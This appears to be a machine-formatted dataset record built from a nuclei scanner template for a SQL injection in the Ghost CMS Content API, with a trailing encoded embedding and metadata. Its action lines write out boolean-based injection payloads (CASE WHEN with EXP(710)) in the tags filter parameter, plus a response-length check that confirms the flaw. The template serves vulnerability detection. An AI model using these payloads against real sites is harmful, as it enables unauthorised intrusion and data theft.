# Slot: 43ddd1d3fc7af3ea
## Domain
security/nuclei/critical

## Invariant
Ghost CMS Content API - SQL Injection

## Context
tags: cve, cve2026, ghost, ghostcms, sqli, vuln, vkev
cwe: CWE-89
provenance: nuclei-templates/http/cves/2026/CVE-2026-26980.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/ghost/api/content/tags/?key={{api_key}}&filter=slug:-null']
- mimic:http_request method=GET paths=["{{BaseURL}}/ghost/api/content/tags/?key={{api_key}}&filter=slug:['||CASE WHEN 1=1 THEN 0 ELSE EXP(710) END||',{{first_slug}}]", "{{BaseURL}}/ghost/api/content/tags/?key={{api_key}}&filter=slug:['||CASE WHEN 1=0 THEN 0 ELSE EXP(710) END||',{{first_slug}}]"]

## Gate
- dsl part=body values=['len(body_1) != len(body_2)'] cond=or

## Embedding
4uvv8RHrBPry/w0BDP0D9gH/+wMJBAnw4gDw3fjKDen67A76+fsFChoC9wIG5gQLCREF/PYV//MQCQokARPUF/UU9OL6/PMA8CUUDg0DAADp/QDy+wr6HiH+AOgR+fPwCfgBcfr64vMIEv/sBAgGCgvw++wQC+b7APMKDxYHCxX7BAgF5/8DDQX4GP3q+Ab7+A/zFej2/RfzIPoQCgYC/gHl9TkF2uwQAP37/Prv9AH5CwkT7RL1Hwn17/8YAvb2+f4G8wD9Ce8v/O8D4e708Av68xUL+OD8+xQYD+Qc8IEG9efm8PsA9wwGD/fcCAIL4/P/AfT94hQOLwr55g0I+eURDP0ZCgjz9/ndIfj/7wgJ/SEBFQr89vsIEAXz/eMFBQ7xKvbmL/L2EwXwCQ0V+AD7CPYlCAEb7fz78PIe9aYLDgwC8Q7o1uoLFPkKBhgG4gf98g02I+4EACcRHu8JFRIXDAMJB/zoBgkSCvEA7gr6Agn89xUYEO4FCgj6EBfl

## Metadata
- source: marked
- severity: critical
